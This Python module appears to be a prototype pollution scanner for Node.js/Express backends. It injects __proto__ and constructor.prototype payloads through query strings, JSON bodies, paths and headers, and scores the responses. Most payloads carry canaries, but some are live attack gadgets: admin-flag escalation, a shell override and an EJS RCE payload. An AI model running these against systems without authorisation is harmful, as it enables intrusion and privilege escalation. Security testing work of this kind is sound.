"""
Prototype Pollution Scanner — Detects prototype pollution in JS-based backends

Tests for:
- __proto__ injection in JSON bodies and query parameters
- constructor.prototype pollution
- Nested property injection (__proto__, prototype, constructor chains)
- Node.js/Express detection via X-Powered-By header
- Response-reflected pollution (key appears in response)
- Status-code-based detection (500/change = potential impact)
"""

import asyncio
import json
import logging
import re
import urllib.parse
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Set

import aiohttp

logger = logging.getLogger("prototype_scanner")


@dataclass
class PrototypePollutionResult:
    url: str
    technique: str
    vector: str
    confidence: float
    vulnerable: bool
    details: str = ""


# Canary values to inject — should not exist in clean responses
_CANARY = "ppoll_d3t3ct"
_CANARY_NUM = 13371337

# Injection payloads: (technique_label, json_payload_generator, query_param_generator)
_PROTO_PAYLOADS = [
    # Basic __proto__ in JSON body
    (
        "__proto__ JSON",
        lambda c: {"__proto__": {"polluted": c}},
        lambda c: f"__proto__[polluted]={c}",
    ),
    # constructor.prototype in JSON
    (
        "constructor.prototype JSON",
        lambda c: {"constructor": {"prototype": {"polluted": c}}},
        lambda c: f"constructor[prototype][polluted]={c}",
    ),
    # Nested __proto__ (bypass naive filters)
    (
        "nested __proto__",
        lambda c: {"a": {"__proto__": {"polluted": c}}},
        lambda c: f"a[__proto__][polluted]={c}",
    ),
    # Prototype via array-like key
    (
        "array __proto__",
        lambda c: {"0": {"__proto__": {"polluted": c}}},
        lambda c: f"0[__proto__][polluted]={c}",
    ),
    # __proto__ with toString/valueOf override (DoS potential)
    (
        "__proto__.toString override",
        lambda c: {"__proto__": {"toString": c, "polluted": c}},
        lambda c: f"__proto__[toString]={c}&__proto__[polluted]={c}",
    ),
    # Direct prototype property set
    (
        "direct prototype",
        lambda c: {"prototype": {"polluted": c}},
        lambda c: f"prototype[polluted]={c}",
    ),
]

# Additional deep-nested payloads for comprehensive testing
_DEEP_PAYLOADS = [
    (
        "__proto__ status override",
        lambda c: {"__proto__": {"status": 200, "polluted": c}},
    ),
    (
        "__proto__ admin flag",
        lambda c: {"__proto__": {"admin": True, "isAdmin": True, "polluted": c}},
    ),
    (
        "__proto__ shell injection",
        lambda c: {"__proto__": {"shell": "/proc/self/exe", "polluted": c}},
    ),
    # __defineGetter__ (bypasses some proto-pollution guards)
    (
        "__defineGetter__ override",
        lambda c: {"__defineGetter__": {"polluted": c}},
    ),
    # Object.assign spread pollution via __proto__
    (
        "__proto__ outputFunctionName (RCE in EJS)",
        lambda c: {"__proto__": {"outputFunctionName": f"x;console.log('{c}')//"}},
    ),
]


class PrototypePollutionScanner:
    """Detects prototype pollution vulnerabilities in Node.js/Express apps."""

    def __init__(self, config=None):
        self.config = config
        self.timeout = getattr(config, "timeout", 15) if config else 15
        self.max_concurrent = 15  # v7.0: raised from 5 for parallel pipeline
        self._semaphore = asyncio.Semaphore(self.max_concurrent)

    async def scan(
        self, url: str, session: aiohttp.ClientSession
    ) -> List[PrototypePollutionResult]:
        """Run all prototype pollution tests against a URL."""
        results: List[PrototypePollutionResult] = []

        # Detect if backend is Node.js/Express (higher confidence if so)
        is_node = await self._detect_node(url, session)

        # Cache baseline once (avoid redundant HTTP requests)
        baseline = await self._get_baseline(url, session)
        if baseline is None:
            return results

        # Phase 1: Query parameter injection
        qp_results = await self._test_query_params(url, session, is_node, baseline)
        results.extend(qp_results)

        # Phase 2: JSON body injection
        json_results = await self._test_json_body(url, session, is_node, baseline)
        results.extend(json_results)

        # Phase 3: Deep nested payloads (JSON only)
        deep_results = await self._test_deep_payloads(url, session, is_node, baseline)
        results.extend(deep_results)

        # Phase 4: URL path segment pollution
        path_results = await self._test_path_segment(url, session, is_node, baseline)
        results.extend(path_results)

        # Phase 5: Header-based pollution
        header_results = await self._test_header_pollution(url, session, is_node, baseline)
        results.extend(header_results)

        return results

    async def _detect_node(
        self, url: str, session: aiohttp.ClientSession
    ) -> bool:
        """Check if the target runs Node.js/Express/Deno/Bun via response headers."""
        try:
            async with self._semaphore:
                async with session.get(
                    url, timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=True, ssl=False,
                ) as resp:
                    powered = resp.headers.get("X-Powered-By", "").lower()
                    server = resp.headers.get("Server", "").lower()
                    # Express sets X-Powered-By: Express by default
                    if any(fw in powered for fw in ("express", "next.js", "koa", "hapi", "fastify")):
                        return True
                    if any(rt in server for rt in ("node", "deno", "bun")):
                        return True
                    # JSON API with no explicit server header — likely Node.js
                    ct = resp.headers.get("Content-Type", "")
                    if "application/json" in ct and not server:
                        return True
                    # ETag format: W/"xx-hash" is typical of Express
                    etag = resp.headers.get("ETag", "")
                    if re.match(r'W/"[0-9a-f]+-[0-9a-zA-Z+/=]+"', etag):
                        return True
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass
        return False

    async def _test_query_params(
        self, url: str, session: aiohttp.ClientSession, is_node: bool,
        baseline: Dict,
    ) -> List[PrototypePollutionResult]:
        """Test prototype pollution via query parameters."""
        results = []

        for technique, _, qp_gen in _PROTO_PAYLOADS:
            try:
                canary = f"{_CANARY}_{technique[:8].replace(' ', '')}"
                param_str = qp_gen(canary)

                # Append to URL
                sep = "&" if "?" in url else "?"
                test_url = f"{url}{sep}{param_str}"

                async with self._semaphore:
                    async with session.get(
                        test_url,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=True,
                        ssl=False,
                    ) as resp:
                        status = resp.status
                        body = await resp.text()

                        vuln, conf = self._analyze_response(
                            baseline, status, body, canary, is_node
                        )
                        if vuln:
                            results.append(
                                PrototypePollutionResult(
                                    url=url,
                                    technique=technique,
                                    vector=f"GET {param_str}",
                                    confidence=conf,
                                    vulnerable=True,
                                    details=f"Status: {status}, canary reflected: {canary in body}",
                                )
                            )
            except Exception as e:
                logger.debug(f"Proto query test failed for {url}: {e}")
        return results

    async def _test_json_body(
        self, url: str, session: aiohttp.ClientSession, is_node: bool,
        baseline: Dict,
    ) -> List[PrototypePollutionResult]:
        """Test prototype pollution via JSON body POST/PUT."""
        results = []

        for technique, json_gen, _ in _PROTO_PAYLOADS:
            for method in ("POST", "PUT", "PATCH"):
                try:
                    canary = f"{_CANARY}_{method}_{technique[:6].replace(' ', '')}"
                    payload = json_gen(canary)

                    async with self._semaphore:
                        req_method = getattr(session, method.lower())
                        async with req_method(
                            url,
                            json=payload,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                            allow_redirects=True,
                            ssl=False,
                        ) as resp:
                            status = resp.status
                            body = await resp.text()

                            vuln, conf = self._analyze_response(
                                baseline, status, body, canary, is_node
                            )
                            if vuln:
                                results.append(
                                    PrototypePollutionResult(
                                        url=url,
                                        technique=technique,
                                        vector=f"{method} JSON: {json.dumps(payload)[:200]}",
                                        confidence=conf,
                                        vulnerable=True,
                                        details=f"Status: {status}, method: {method}",
                                    )
                                )
                                break  # One method per technique is enough
                except Exception as e:
                    logger.debug(f"Proto JSON test failed for {url}: {e}")
        return results

    async def _test_deep_payloads(
        self, url: str, session: aiohttp.ClientSession, is_node: bool,
        baseline: Dict,
    ) -> List[PrototypePollutionResult]:
        """Test deep/advanced prototype pollution payloads."""
        results = []

        for technique, json_gen in _DEEP_PAYLOADS:
            try:
                canary = f"{_CANARY}_deep"
                payload = json_gen(canary)

                async with self._semaphore:
                    async with session.post(
                        url,
                        json=payload,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=True,
                        ssl=False,
                    ) as resp:
                        status = resp.status
                        body = await resp.text()

                        vuln, conf = self._analyze_response(
                            baseline, status, body, canary, is_node
                        )
                        if vuln:
                            results.append(
                                PrototypePollutionResult(
                                    url=url,
                                    technique=technique,
                                    vector=f"POST JSON: {json.dumps(payload)[:200]}",
                                    confidence=conf,
                                    vulnerable=True,
                                    details=f"Status: {status}",
                                )
                            )
            except Exception as e:
                logger.debug(f"Proto deep test failed for {url}: {e}")
        return results

    async def _get_baseline(
        self, url: str, session: aiohttp.ClientSession
    ) -> Optional[Dict]:
        """Get baseline response characteristics."""
        try:
            async with self._semaphore:
                async with session.get(
                    url,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=True,
                    ssl=False,
                ) as resp:
                    body = await resp.text()
                    return {
                        "status": resp.status,
                        "length": len(body),
                        "body": body[:5000],
                        "content_type": resp.headers.get("Content-Type", ""),
                    }
        except Exception:
            return None

    def _analyze_response(
        self,
        baseline: Dict,
        status: int,
        body: str,
        canary: str,
        is_node: bool,
    ) -> tuple:
        """Analyze response for signs of prototype pollution.

        Returns:
            (is_vulnerable: bool, confidence: float)
        """
        confidence = 0.0
        signals = []

        # 1. Canary reflected in response body
        if canary in body:
            confidence += 0.4
            signals.append("canary_reflected")

        # 2. "polluted" key appears in a JSON response
        if '"polluted"' in body and '"polluted"' not in baseline.get("body", ""):
            confidence += 0.3
            signals.append("new_polluted_key")

        # 3. Status code changed dramatically (500 = crash from pollution)
        #    Exclude 404/405/301/302/303 as they indicate routing, not pollution
        if status == 500 and baseline["status"] != 500:
            confidence += 0.25
            signals.append("server_error")
        elif status != baseline["status"] and status not in (301, 302, 303, 404, 405):
            confidence += 0.15
            signals.append("status_changed")

        # 4. Response length changed significantly
        len_diff = abs(len(body) - baseline["length"])
        if len_diff > 200 and baseline["length"] > 0:
            ratio = len_diff / max(baseline["length"], 1)
            if ratio > 0.3:
                confidence += 0.1
                signals.append("length_changed")

        # 5. Error messages indicating pollution impact
        error_patterns = [
            r"cannot read propert",
            r"undefined is not",
            r"typeerror",
            r"__proto__",
            r"prototype",
            r"object\.assign",
            r"merge.*recursiv",
        ]
        for pat in error_patterns:
            if re.search(pat, body, re.I) and not re.search(pat, baseline.get("body", ""), re.I):
                confidence += 0.15
                signals.append(f"error_pattern:{pat}")
                break

        # 6. Node.js backend bonus (proto pollution is predominantly a JS issue)
        if is_node and confidence > 0:
            confidence += 0.15
            signals.append("node_backend")

        # Cap at 1.0
        confidence = min(confidence, 1.0)

        # Threshold: at least 0.3 confidence to report
        is_vuln = confidence >= 0.3

        if is_vuln:
            logger.info(
                f"Prototype pollution detected (conf={confidence:.0%}): signals={signals}"
            )

        return is_vuln, confidence

    # ──────────────────────────────────────────────────────────
    # Phase 4: URL path segment pollution
    # ──────────────────────────────────────────────────────────

    async def _test_path_segment(
        self, url: str, session: aiohttp.ClientSession, is_node: bool,
        baseline: Dict,
    ) -> List[PrototypePollutionResult]:
        """Test prototype pollution via URL path segments.
        
        Some Express routers pass path segments through param parsers
        that can trigger prototype pollution (e.g. /api/__proto__/polluted).
        """
        results = []
        parsed = urllib.parse.urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        path_payloads = [
            ("__proto__/polluted", f"{base}/__proto__/polluted/{_CANARY}"),
            ("constructor/prototype", f"{base}/constructor/prototype/polluted/{_CANARY}"),
            ("__proto__ in REST param", f"{base}/api/__proto__?polluted={_CANARY}"),
        ]

        for technique, test_url in path_payloads:
            try:
                canary = f"{_CANARY}_path"
                async with self._semaphore:
                    async with session.get(
                        test_url,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=True, ssl=False,
                    ) as resp:
                        status = resp.status
                        body = await resp.text()

                vuln, conf = self._analyze_response(baseline, status, body, canary, is_node)
                if vuln:
                    results.append(PrototypePollutionResult(
                        url=url, technique=f"path segment: {technique}",
                        vector=f"GET {test_url}", confidence=conf,
                        vulnerable=True, details=f"Status: {status}",
                    ))
            except Exception as e:
                logger.debug(f"Proto path test failed: {e}")
        return results

    # ──────────────────────────────────────────────────────────
    # Phase 5: Header-based pollution
    # ──────────────────────────────────────────────────────────

    async def _test_header_pollution(
        self, url: str, session: aiohttp.ClientSession, is_node: bool,
        baseline: Dict,
    ) -> List[PrototypePollutionResult]:
        """Test prototype pollution via HTTP headers.
        
        Some middleware parses headers into objects that may be
        vulnerable to prototype pollution via crafted header names.
        """
        results = []
        canary = f"{_CANARY}_hdr"

        header_payloads = [
            ("__proto__[polluted]", canary),
            ("constructor[prototype][polluted]", canary),
            ("X-Forwarded-__proto__", json.dumps({"polluted": canary})),
        ]

        for hdr_name, hdr_val in header_payloads:
            try:
                headers = {hdr_name: hdr_val}
                async with self._semaphore:
                    async with session.get(
                        url, headers=headers,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=True, ssl=False,
                    ) as resp:
                        status = resp.status
                        body = await resp.text()

                vuln, conf = self._analyze_response(baseline, status, body, canary, is_node)
                if vuln:
                    results.append(PrototypePollutionResult(
                        url=url, technique=f"header pollution: {hdr_name}",
                        vector=f"Header {hdr_name}: {hdr_val}",
                        confidence=conf, vulnerable=True,
                        details=f"Status: {status}",
                    ))
            except Exception as e:
                logger.debug(f"Proto header test failed: {e}")
        return results
